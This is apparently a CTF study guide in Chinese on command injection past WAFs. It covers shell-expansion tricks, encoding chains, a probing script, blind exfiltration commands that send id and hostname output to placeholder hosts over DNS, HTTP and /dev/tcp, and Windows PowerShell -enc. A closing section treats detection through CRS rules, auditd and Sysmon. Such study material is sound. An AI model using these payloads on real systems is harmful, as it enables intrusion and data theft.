---
title: "CTF Web - 命令注入的 WAF 变形与盲区"
categories: ["web"]
topics:
  - "shell 元字符与分词展开顺序"
  - "空白替代 $IFS 与重定向"
  - "关键字拆分与路径通配"
  - "base64/printf/xxd 编码链"
  - "无回显 DNS/HTTP/时间外带"
  - "Windows cmd 与 PowerShell 转义差异"
signals:
  - "响应含 sh: 1: id: not found 或 sh: 1: /bin/xx: not found"
  - "页面回显 uid=33(www-data) gid=33(www-data) groups=33(www-data)"
  - "输入 127.0.0.1;sleep 5 后 time_total 增加约 5 秒"
  - "响应含 'id' is not recognized as an internal or external command"
  - "响应含 The syntax of the command is incorrect.（cmd.exe 报错）"
  - "仅 ; 与 | 被 403，换成 $() 或 %0a 后返回 200"
  - "DNS 日志出现 <随机串>.attacker.tld 的 A 查询"
  - "响应含 ping: unknown host 或 invalid option -- 'o'"
load_when: "注入点存在但常规 ; id 被 WAF 拦截时加载：按 shell 语义重写命令（空白、关键字、编码链），并判断回显、时间盲还是外带"
---

# CTF Web - 命令注入的 WAF 变形与盲区

> **适用版本**：bash 5.1–5.2、dash 0.5.12（Debian 12/Ubuntu 22.04–24.04）、busybox 1.36、PHP 8.1–8.3、Java 17/21、Node 18/20/22、Python 3.10–3.12；Windows 侧为 cmd.exe（Win10 22H2 / Win11 23H2–24H2）与 PowerShell 5.1 / 7.4。
> **最后更新**：2026-12-13
> **覆盖**：命令拼接的四种落地形态、shell 分词与展开顺序、空白/关键字/路径三类变形、编码链构造、无回显外带、Windows 转义差异，以及 CRS 与主机侧日志的检测证据。
> **参考**：见文末「参考来源」；`$IFS`、`$()`、`/dev/tcp` 等原语均在 bash 5.2 上验证，dash/busybox 的差异逐条注明。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

命令注入的 triage 要同时回答三件事：**有没有 shell**、**回显在哪**、**WAF 拦的是哪个字符**。很多题目「注入成功但拿不到结果」，原因是没有 shell（`Runtime.exec` 直接 execve）或 stdout 未回传，而不是载荷写错。

| 观察点 | 含义 | 下一步 |
| --- | --- | --- |
| 响应含 `sh: 1: id: not found` | 有 shell（`/bin/sh -c`），但命令不存在或 PATH 被清 | 换绝对路径 `/bin/id`、`/usr/bin/id` |
| 回显 `uid=33(www-data)` | 命令执行且 stdout 回传 | 直接取数，转向读文件/提权 |
| `127.0.0.1;sleep 5` 使 `time_total` +5s | 有 shell 且同步执行（无回显也能盲注） | 建立时间基线，测 `ping -c`/`read -t` |
| 响应含 `'id' is not recognized as an internal or external command` | Windows cmd，命令名错但已执行 | 换 `whoami`、`dir`、`type` |
| 响应含 `The syntax of the command is incorrect.` | cmd 解析到畸形参数（`^`/`&` 处理差异） | 用 `&` 而非 `;`，注意 `^` 转义 |
| 仅 `;`/`管道` 被 403，`$()` 返回 200 | WAF 是字符黑名单，未做 shell 语义 | 用 `$()`、反引号、`%0a` 替代 |
| 响应含 `ping: unknown host` 且输入被拼进 `ping` | 参数注入而非命令注入 | 试 `-o`、`-f`、`--help` 类选项注入 |
| `invalid option -- 'x'`（getopt 报错） | 参数被传给某个 CLI 且未校验前导 `-` | 找可写文件/读文件类选项（`-o`、`-i`） |
| DNS 侧出现 `<base64>.attacker.tld` | 盲注外带成功 | 改 HTTP 外带提高带宽，或用 DNS 分块 |
| 输入含 `%0a` 后页面结构变化 | 换行被解码成命令分隔符 | 用 `%0a` 替代 `;`，注意 CRLF 与日志注入 |
| 返回 500 且错误里有 `syntax error near unexpected token` | 载荷进入 shell 但语法错 | 检查引号配对与括号闭合 |
| `Content-Type: text/plain` 时通过、表单不通过 | WAF 只解析表单参数 | 改传输形态而非载荷 |

关键区分：**命令注入**（拼进 `sh -c` 的整串）与**参数注入**（拼进 argv 的某一项）利用方式完全不同。Java 的 `Runtime.exec(String)` 用 `StringTokenizer` 拆 token 后直接 `execve`，`;id` 只会被当成一个参数传给目标程序，不会产生第二条命令——此时唯一的路是找目标程序的危险选项（`-o`、`--output`、`-exec`）。

## 核心知识点

### 四种落地形态决定「有没有 shell」

| 形态 | 代表实现 | 是否经 shell | `;id` 是否执行 | 变形重点 |
| --- | --- | --- | --- | --- |
| 字符串拼接进 shell | PHP `system/exec/shell_exec/passthru/反引号`、Python `os.system`、Node `child_process.exec` | 是（`/bin/sh -c`） | 是 | 元字符、空白、编码链 |
| 数组参数、无 shell | Java `Runtime.exec(String[])`、`ProcessBuilder`、Node `execFile`、Python `subprocess.run(list)` | 否 | 否 | 参数注入、危险选项 |
| 模板/配置二次执行 | 模板引擎 `system()` 回调、`.sh` 脚本拼接 | 视实现 | 视实现 | 先确认解释器 |
| 语言内建执行 | PHP `eval`、`assert`、`preg_replace /e`（7.0 已移除） | 否 | 否 | 属代码注入，另文处理 |

`Runtime.exec(String)` 的坑值得单独记：它按空白切分（不处理引号），因此 `ping -c 1 127.0.0.1;id` 会变成 `ping` 加 6 个参数，`id` 只是 ping 的最后一个参数。想让元字符生效，必须存在 `sh -c` 包装（如 `new String[]{"/bin/sh","-c",cmd}`）。验证方法是看响应里是否出现 `sh: 1: ...` 这种 shell 前缀报错。

PHP 侧还有一层：`escapeshellcmd()` 转义 `&#;`|*?~<>^()[]{}$\`、换行与 `\xFF`，但**不转义空格**，所以它挡得住命令拼接、挡不住参数注入；`escapeshellarg()` 给整串加单引号，才真正消除注入（除非单引号被绕过）。

### shell 的分词与展开顺序

bash 处理一条命令的顺序是：词法（引号、反斜杠）→ 展开（brace、tilde、参数、命令替换、算术）→ 分词（word splitting）→ 通配（glob）→ 重定向 → 执行。变形之所以成立，全靠这条链上的两个性质：

1. **分词发生在参数展开之后**，且只对未加引号的展开结果生效。`$IFS` 默认是空格/TAB/换行，展开后正好充当分隔符。
2. **空展开会被删除**。`$@`、`$9` 在没有对应参数时展开为空，且不加引号时整个 word 消失，于是 `wh$@oami` 等价于 `whoami`。

常用原语的实测结果（bash 5.2）：

```bash
bash -c 'printf "%s\n" cat$IFS/etc/passwd'      # 被拆成 cat 与 /etc/passwd 两个 word
bash -c 'printf "%s\n" cat</etc/passwd'         # < 重定向，不需要空格
bash -c 'echo wh$@oami'                         # 输出 whoami
bash -c 'echo ${PATH:0:1}bin${PATH:0:1}cat'     # 输出 /bin/cat（PATH 首字符是 /）
bash -c 'echo {cat,/etc/passwd}'                # brace expansion：cat /etc/passwd
```

差异点：`{a,b}` 是 bash 特性，dash/POSIX sh 不展开；`$'...'`（ANSI-C quoting）同样是 bash 特性；`${PATH:0:1}` 属参数展开子串，POSIX 也支持但写法是 `${PATH%${PATH#?}}`。目标用 `/bin/sh`（Debian 上是 dash）时，优先用 `$IFS`、`<`、引号拼接这类通用原语。

### 关键字与路径混淆的边界

三类手法各有失效条件：

- **引号拼接**：`c'a't`、`c"a"t`、`c\at` 在 shell 词法阶段合并为 `cat`。失效条件：目标把整串做了 `escapeshellarg`，或入口本身不是 shell（Java 数组参数）。
- **通配**：`/bin/c?t`、`/???/c?t`、`/bin/[c]at`。失效条件：目录内匹配到多个文件时 glob 展开成多个参数，命令行为可能报错；`c?t` 在 `/bin` 下同时匹配 `cat`、`cut` 时会失败——用 `[c]at` 或更长的模式收窄。
- **命令替换**：`$(echo Y2F0|base64 -d)`、`` `echo Y2F0|base64 -d` ``。失效条件：`$()` 在双引号内仍会执行，但若外层已用单引号包裹则不展开。

WAF 侧的对抗在于「它是否做了 shell 词法分析」。只做正则的规则会被引号与通配轻易绕过；做了 token 化的规则（如 CRS 932 组用 `t:cmdLine`、`t:normalisePath` 一类变换先归一化再匹配，具体变换行为以规则文件为准，**未逐一验证**）则能识别 `c'a't`。判断方法：把同一命令写成「原形 / 引号 / 通配 / 替换」四档，若四档拦截结果一致，说明是语义/归一化检测，转编码链。

### 编码链：把命令变成「无意义字符」

编码链的价值在于 WAF 侧看到的是无关键字的高熵串，而解码动作发生在目标 shell 里。四条常用链，按可移植性排序：

| 链 | 构造（示意） | 依赖 | 注意事项 |
| --- | --- | --- | --- |
| base64 | `echo <B64> \| base64 -d \| sh` | coreutils/base64 | `+` 在 query 中会被解成空格，需 `%2B`；`=` 补齐可能被截断 |
| printf | `printf '\x63\x61\x74' \| sh` | bash/dash 内建 | `\x` 在 dash 的 `printf` 中支持，但 `%b` 语义不同 |
| xxd | `echo 636174 \| xxd -r -p \| sh` | vim-common | 容器镜像常无 xxd，先 `command -v xxd` |
| $'...' | `$'\x63\x61\x74'` | bash only | dash 不支持，`sh -c` 下会原样输出 |

构造时先在本地验证再打远程，命令模板：

```bash
# 生成本地可执行的 base64 单行，并自测
P='cat /etc/passwd'
B=$(printf %s "$P" | base64 -w0); echo "echo $B|base64 -d|sh"
sh -c "echo $B|base64 -d|sh" | head -2
```

注意 `base64 -w0`（GNU）与 `base64` 默认换行（BSD/macOS）的差异；换行会让载荷在 URL 里断成两段。

### 无回显：时间、DNS、HTTP 三条外带路径

- **时间盲**：`sleep 5` 最直接，但部分 WAF 拦 `sleep`；替代有 `ping -c 5 127.0.0.1`（依赖 ICMP 权限，容器内常可用）、`read -t 5`（需 stdin 可读，非交互下会立即返回）、大循环 `for i in $(seq 200000); do :; done`（受 CPU 影响，抖动大）。判定要三次取中位数，且与基线差 >2s。
- **DNS**：`nslookup $(id|base64 -w0).x.tld`，或 `ping -c1 $(whoami).x.tld`。限制是单标签 ≤63 字符、全名 ≤253，超出需分块；`dig`/`nslookup`/`host` 不一定齐全，`getent hosts` 也可用。
- **HTTP**：`curl http://x/$(id|base64 -w0)`、`wget -qO- http://x/?d=$(...)`。带宽最大，但出网常被限制。
- **写文件**：`id > /var/www/html/o.txt`，适合已知 web 根且目录可写；也可写 `/tmp` 后用 LFI 读。
- **bash `/dev/tcp`**：`exec 3<>/dev/tcp/1.2.3.4/80; echo -e 'GET / HTTP/1.0\r\n\r\n' >&3; cat <&3`。仅在 bash 且未禁用该特性时可用。

外带前先确认目标出网能力：`curl -sS -m 3 http://<你的监听>/ping` 或 `getent hosts <域名>`，失败就别在 DNS 上耗时间。

### Windows 侧：cmd 与 PowerShell 的转义差异

cmd.exe 的分隔符是 `&`、`&&`、`|`、`||`，**不是** `;`；转义字符是 `^`（对 `&`、`|`、`>` 等）。`%VAR%` 在**整行解析时**一次性展开，因此 `set a=whoami & %a%` 在同一行不生效，需要 `cmd /v:on` 加 `!a!`（延迟展开）。

PowerShell 的转义字符是反引号 `` ` ``，语句分隔是 `;`，子表达式是 `$()`；`-EncodedCommand` 接受 base64 编码的 **UTF-16LE** 脚本，`-c` 是 `-Command` 的别名，`-e` 是 `-EncodedCommand` 的别名。跨层调用（cmd → powershell）时引号会被剥两层，稳妥做法是全部用编码参数：

```powershell
$s = 'whoami; hostname'
$b = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($s))
powershell -NoP -NonI -Enc $b
```

检测侧对这条链非常敏感：`-EncodedCommand`/`-enc`/`-e` 是 Sysmon 与 EDR 的高价值特征，且 base64 解码后可直接还原脚本。真实对抗里更常见的是 `-Command` 加引号混淆，或 `mshta`/`rundll32` 间接执行。

### 检测侧：从 WAF 规则到主机日志

- **WAF**：CRS 的 `REQUEST-932-APPLICATION-ATTACK-RCE` 规则组覆盖 `;`、`$()`、反引号、`${IFS}`、常见命令名（`wget`、`curl`、`nc`）。命中后 `tx.inbound_anomaly_score` 累加，达阈值即 403；日志字段为 `id`（规则号）、`msg`、`data.matcher`、`severity`。字符黑名单型 WAF 则只看 `;`/管道，`$()` 与 `%0a` 常在名单外。
- **auditd**：`execve` 记 `argc`/`argv`/`comm`/`exe`，`auditctl -l` 可确认规则；对 `sh -c` 的调用会记录整串参数，是取证里最直接的证据。
- **Sysmon EventID 1**：`CommandLine`、`ParentCommandLine`、`Image`、`User`；`cmd.exe /c` 与 `powershell.exe -enc` 的父子关系是典型告警特征。EventID 3（网络连接）、11（文件创建）用于外带与落地。
- **应用日志**：nginx `$request` 里的 `%0a` 会被转义成 `\x0a`，但 `$args` 保留原始编码；若后端把参数写进日志再执行（日志注入），会出现同一串既在访问日志又在执行日志里的特征。

## 攻击链与解题流程

### Step 1 确认执行原语与延迟基线
**目的**：先确定「有 shell / 无 shell」和「同步执行 / 异步」，这决定后面所有载荷的形态。
**命令**：

```bash
U='http://T/ping.php'; IP='127.0.0.1'
# 基线：3 次空跑，记录 time_total 分布
for i in 1 2 3; do curl -sS -o /dev/null -w '%{time_total}\n' "$U?ip=$IP"; done
# 探测：分号 + sleep，观察是否稳定 +5s
for i in 1 2 3; do curl -sS -o /dev/null -w '%{time_total}\n' --get "$U" \
  --data-urlencode "ip=$IP;sleep 5"; done
```

**失败分支**：若无延迟且响应正常，说明 `;` 被过滤或没有 shell：改测 `$()`、`%0a`、`&&`；若响应立刻 500 且报 `sh: 1: syntax error`，说明进入了 shell 但引号不配对，改用不带引号的载荷。

### Step 2 摸清 WAF 的字符黑名单
**目的**：用单字符载荷做二分，确定哪些元字符被拦，避免整串被一条规则带走。
**命令**：

```bash
python3 sep_probe.py --url 'http://T/ping.php' --param ip --base '127.0.0.1' \
  --out seps.json
# 输出形如 {"\;": 403, "$()": 200, "%0a": 200, "&&": 403, "`": 200}
```

**失败分支**：若全部 403，说明不是字符黑名单而是整体语义拦截，跳到 Step 4 编码链；若全部 200 但无回显，回到 Step 1 确认是否真的执行（用时间盲交叉验证）。

### Step 3 空白与关键字替代
**目的**：在不触发黑名单的前提下重建命令，优先用 POSIX 通用原语。
**命令**：

```bash
# 逐个试空白替代，看哪个能拼出 /etc/passwd 的内容或产生时间差
for p in 'cat$IFS/etc/passwd' 'cat</etc/passwd' 'cat${IFS}/etc/passwd' \
         'c"a"t /etc/passwd' '/bin/c?t /etc/passwd' 'cat$IFS$9/etc/passwd'; do
  printf '%-26s ' "$p"
  curl -sS -G 'http://T/ping.php' --data-urlencode "ip=127.0.0.1;$p" | head -c 40; echo
done
```

**失败分支**：若 `$IFS` 被拦而 `<` 通过，用重定向形态；若引号拼接被拦（说明做了 shell 词法归一化），改通配 `/???/c?t`；若通配报「参数过多」，用 `[c]at` 收窄匹配。

### Step 4 编码链构造与远程投放
**目的**：在字符级变形全部失败时，把命令编码成无关键字形态，由目标 shell 自行解码。
**命令**：

```bash
# 本地生成 base64 链并自测，再 URL 编码后投放
P='id; uname -a'
B=$(printf %s "$P" | base64 -w0)
PAY="echo $B|base64 -d|sh"
ENC=$(python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1],safe=""))' "$PAY")
curl -sS "http://T/ping.php?ip=127.0.0.1%3B$ENC"
```

**失败分支**：若 `base64` 不存在（报 `base64: not found`），改 `printf '\x69\x64'` 或 `xxd -r -p`；若 `+`/`=` 导致解码失败，先 `tr -d '=\n'` 或用 `base64 -d` 的宽松模式；若整串被 WAF 按高熵拦，缩短到单条命令并把 base64 拆成变量拼接。

### Step 5 外带取数与结果校验
**目的**：无回显时把数据带出来，并确认带出的是目标数据而非缓存/回显错位。
**命令**：

```bash
# DNS 外带（分块，避免超过 63 字符标签）
H=$(hostname | base64 -w0 | tr '+/' '-_' | tr -d '=')
curl -sS --get 'http://T/ping.php' --data-urlencode "ip=127.0.0.1;nslookup $H.ex.tld"
# HTTP 外带（带宽更大）
curl -sS --get 'http://T/ping.php' --data-urlencode \
  "ip=127.0.0.1;curl -sS http://LH:8000/\$(id|base64 -w0)"
```

**失败分支**：若 DNS 无记录，先确认目标能解析外网域名（`getent hosts ex.tld`）；若 HTTP 外带超时，换 `wget` 或写文件后用 LFI 读；若两者都不通，退回纯时间盲注，一个字符一个请求并随机化间隔。

## 常见变体与绕过

1. **`$IFS` 系列**（`$IFS`、`${IFS}`、`$IFS$9`）→ 适用：有 shell 且空格被过滤 → 与主线差异：只换分隔符，命令名不变，最稳。
2. **重定向替代空格**（`cat</etc/passwd`、`cat<>/tmp/x`）→ 适用：空格与 `$IFS` 都被拦 → 差异：`<` 同时改变 stdin，读文件类命令正好可用。
3. **引号/反斜杠拼接**（`c'a't`、`c\at`、`c"a"t`）→ 适用：WAF 只做字符串匹配 → 差异：对做了 shell 词法归一化的规则无效。
4. **通配路径**（`/bin/c?t`、`/???/c?t`、`/bin/[c]at`）→ 适用：`cat` 关键字被拦但路径未拦 → 差异：依赖目标目录内容，匹配多文件时会报错。
5. **brace expansion**（`{cat,/etc/passwd}`、`{,}cat`）→ 适用：bash 且 WAF 未覆盖花括号 → 差异：dash/POSIX sh 下无效，需先确认 `/bin/sh` 指向。
6. **变量子串取字符**（`${PATH:0:1}`、`${PWD:0:1}`）→ 适用：斜杠被拦 → 差异：依赖环境变量内容，PATH 为空时失效。
7. **base64 链**（`echo <b64>|base64 -d|sh`）→ 适用：关键字全被拦 → 差异：整串高熵，可能触发混淆分类器；注意 `+`/`=` 的传输问题。
8. **printf/xxd 链**（`printf '\x69\x64'|sh`、`echo 6964|xxd -r -p|sh`）→ 适用：base64 被拦或不存在 → 差异：依赖 `printf`/`xxd` 的可执行性，需先探测。
9. **`$()` 与反引号互换**（`$(id)` / `` `id` ``）→ 适用：只拦其中一种 → 差异：反引号在嵌套时转义更麻烦，优先 `$()`。
10. **换行注入**（`%0a`、`%0d%0a`）→ 适用：`;` 与管道被拦，且上游把编码解码为换行 → 差异：某些框架会把 `%0a` 当参数分隔，需实测。
11. **参数注入**（`-o`、`--output`、`-f`、`-exec`）→ 适用：无 shell（Java/`execFile`）或命令前有固定参数 → 差异：不产生第二条命令，靠目标程序的选项读写文件。
12. **Windows 侧展开**（`cmd /v:on` + `!var!`、`powershell -enc`）→ 适用：目标是 Windows → 差异：分隔符换成 `&`，转义换成 `^`/反引号，编码从 UTF-16LE 走。

## 工具与脚本模板

| 工具 | 用途 | 关键参数 |
| --- | --- | --- |
| `commix` | 自动化命令注入探测与利用 | `--os-cmd`、`--level 3`、`--tamper` |
| `curl` | 精确控制编码与形态 | `--data-urlencode`、`-G`、`-w '%{time_total}'` |
| `sqlmap`（同类思路） | 时间盲的统计方法可复用 | `--time-sec`、`--technique=T` |
| `dnslog`/`ceye` | DNS/HTTP 外带接收 | 子域名拼接、轮询接口 |
| `tcpdump` | 确认外带流量是否真的发出 | `-ni any port 53 or port 80` |
| `auditd`（`ausearch`） | 主机侧 execve 证据 | `ausearch -sc execve -i`、`auditctl -l` |
| `Sysmon` | Windows 进程命令行与父子关系 | EventID 1、3、11；`sysmon -c` |
| `GTFOBins` | 查某二进制能否读文件/执行命令 | 按功能检索 `file read`、`shell` |
| `LOLBAS` | Windows 原生二进制滥用 | `certutil`、`bitsadmin`、`mshta` |
| `bashfuscator` | 生成分层混淆的命令串 | `-f`、`-s 1`（注意高熵特征） |
| `busybox` | 精简环境下的命令替代 | `busybox sh -c`、`busybox nc` |
| `nuclei` | 批量已知注入点模板 | `-t rce/`、`-rl` |

可复制的字符矩阵探测器：固定前缀与基线，逐个投放「分隔符 + 命令」，同时记录状态码与延迟，输出「哪些分隔符可用、哪些被拦、哪些能产生时间差」。

```python
#!/usr/bin/env python3
# sep_probe.py —— 命令分隔符 × 空白形态矩阵（仅用于授权测试）
# 用法: python3 sep_probe.py --url http://T/ping.php --param ip --base 127.0.0.1
import argparse, json, statistics, time
import requests

# 每个候选 = (说明, 拼接模板, 期望是否产生 2s 以上延迟)
CANDIDATES = [
    ("semicolon", "{base};sleep 2", True),
    ("and_and",   "{base}&&sleep 2", True),
    ("pipe",      "{base}|sleep 2", True),
    ("newline",   "{base}%0asleep 2", True),
    ("subshell",  "$(sleep 2)", True),
    ("backtick",  "`sleep 2`", True),
    ("ifs_space", "{base}${IFS}id", False),
    ("redirect",  "{base};cat</etc/hostname", False),
    ("quote_cat", "c'a't /etc/hostname", False),
    ("glob_cat",  "/bin/c?t /etc/hostname", False),
    ("brace",     "{{cat,/etc/hostname}}", False),
]


def timed_get(url: str, param: str, value: str, timeout: float) -> tuple:
    """返回 (状态码, 秒)；超时单独标记，避免把超时当成功"""
    t0 = time.perf_counter()
    try:
        r = requests.get(url, params={param: value}, timeout=timeout)
        return r.status_code, time.perf_counter() - t0, r.text[:80]
    except requests.Timeout:
        return "TIMEOUT", time.perf_counter() - t0, ""
    except requests.RequestException as e:
        return "ERR", 0.0, str(e)[:60]


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", required=True)
    ap.add_argument("--param", required=True)
    ap.add_argument("--base", default="127.0.0.1")
    ap.add_argument("--repeat", type=int, default=3)
    ap.add_argument("--out", default="seps.json")
    a = ap.parse_args()

    # 基线：先测 3 次空请求，取中位数作为参照
    base_times = [timed_get(a.url, a.param, a.base, 15)[1] for _ in range(a.repeat)]
    base = statistics.median(base_times)
    print(f"baseline={base:.2f}s")

    rows = []
    for name, tpl, expect_delay in CANDIDATES:
        payload = tpl.format(base=a.base)
        codes, times, notes = [], [], []
        for _ in range(a.repeat):
            c, dt, body = timed_get(a.url, a.param, payload, 15)
            codes.append(c); times.append(dt); notes.append(body)
            time.sleep(0.3)                 # 固定短间隔，避免速率层干扰
        med = statistics.median(times)
        rows.append({
            "name": name, "payload": payload,
            "codes": sorted(set(map(str, codes))),
            "median_s": round(med, 2),
            # 延迟显著大于基线即视为「进入执行」的强信号
            "delay": bool(med - base > 1.5) if expect_delay else None,
            "note": notes[0],
        })
        print(f"{name:10} {str(rows[-1]['codes']):12} +{med - base:5.2f}s  {rows[-1]['note'][:50]}")

    # 判读：codes 含 403 且无延迟 = 被 WAF 拦；200 且有延迟 = 可用分隔符
    json.dump(rows, open(a.out, "w", encoding="utf-8"), indent=2, ensure_ascii=False)
    usable = [r["name"] for r in rows if r["delay"] is True]
    print(f"\n可用分隔符: {usable or '无（转编码链）'}")


if __name__ == "__main__":
    main()
```

读数方法：`codes` 里 403 且延迟为 0 → 该分隔符被 WAF 拒；200 且延迟 ≈+2s → 可用；`TIMEOUT` 且耗时接近超时阈值 → 可能只是网络问题，降 `sleep` 到 1s 重测。`quote_cat`/`glob_cat` 只看是否返回主机名，不看延迟。

## 易错点与验证

| 易错点 | 现象 | 验证方法 |
| --- | --- | --- |
| 把 `Runtime.exec(String)` 当 shell | `;id` 无效，误判「无注入」 | 看有无 `sh: 1:` 前缀报错；无则换参数注入思路 |
| 用 `sleep` 但网络抖动大 | 延迟时有时无，取数全错 | 3 次取中位数，且与基线差 >2s；换 `ping -c` 交叉验证 |
| 忽略 `+` 在 URL 中的语义 | base64 被解成空格，解码失败 | 用 `%2B` 或 `tr` 处理；本地 `curl -G --data-urlencode` 复测 |
| `base64 -w0` 在非 GNU 环境不存在 | 报 `invalid option -- 'w'` | `base64 \| tr -d '\n'` 替代；先 `base64 --help` 探测 |
| 通配匹配到多个文件 | `/bin/c?t` 展开成多个参数报错 | 用 `[c]at` 或 `ls /bin/c?t` 先看匹配集 |
| 在 dash 下用 bash 特性 | `{cat,...}`、`$'...'` 原样输出 | `readlink -f /bin/sh` 确认解释器；改用 `$IFS` |
| 把 403 当「注入失败」 | 实际是 WAF 拦截，载荷根本没到应用 | 对比同参数的无害值：无害值 200、载荷 403 即 WAF |
| 外带域名解析失败仍死磕 DNS | 一直等不到记录 | 先在目标上 `getent hosts ex.tld` 确认出网，再换 HTTP |
| Windows 用 `;` 分隔 | 命令被当成参数，无第二条命令 | 改 `&`/`&&`；注意 `^` 转义与 `%VAR%` 展开时机 |

## 进阶方向

1. **shell 语义细节**：精读 bash 手册的「Shell Expansions」与「Quote Removal」，把 `$IFS`、`$@`、`${var:off:len}` 的边界吃透，这决定你能否在不触发关键字的情况下拼出任意命令。
2. **无 shell 的执行面**：研究 Java `ProcessBuilder`、Node `execFile`、Python `subprocess(list)` 的参数注入（`-o`、`--output`、`-exec`），这是「命令注入失败但仍有 RCE」的常见原因。
3. **CRS 932 规则族**：逐条读 `REQUEST-932-APPLICATION-ATTACK-RCE.conf` 与配套的 `t:` 变换，理解它归一化到什么程度，比在真实目标上盲试有效得多。
4. **Windows 原生二进制**：读 LOLBAS 里 `certutil`、`bitsadmin`、`mshta`、`rundll32` 的参数语义，这些是 `-enc` 被拦后的替代执行链。
5. **检测工程**：把 auditd 的 `execve` 与 Sysmon EventID 1 的字段做成基线，观察「父进程是 web 服务、子进程是 shell」这条最稳的告警规则，理解蓝队为何不依赖关键字。

## 参考来源

- [OWASP - Command Injection](https://owasp.org/www-community/attacks/Command_Injection) （访问于 2026-12-13）
- [OWASP - OS Command Injection Defense Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html) （访问于 2026-12-13）
- [PortSwigger - OS command injection](https://portswigger.net/web-security/os-command-injection) （访问于 2026-12-13）
- [GNU Bash 手册 - Shell Expansions](https://www.gnu.org/software/bash/manual/bash.html) （访问于 2026-12-13）
- [OWASP ModSecurity Core Rule Set 仓库](https://github.com/coreruleset/coreruleset) （访问于 2026-12-13）
- [GTFOBins](https://gtfobins.github.io/) （访问于 2026-12-13）
- [LOLBAS Project](https://lolbas-project.github.io/) （访问于 2026-12-13）
- [Microsoft - Windows 命令参考](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/windows-commands) （访问于 2026-12-13）
- [Sysmon - Sysinternals](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon) （访问于 2026-12-13）
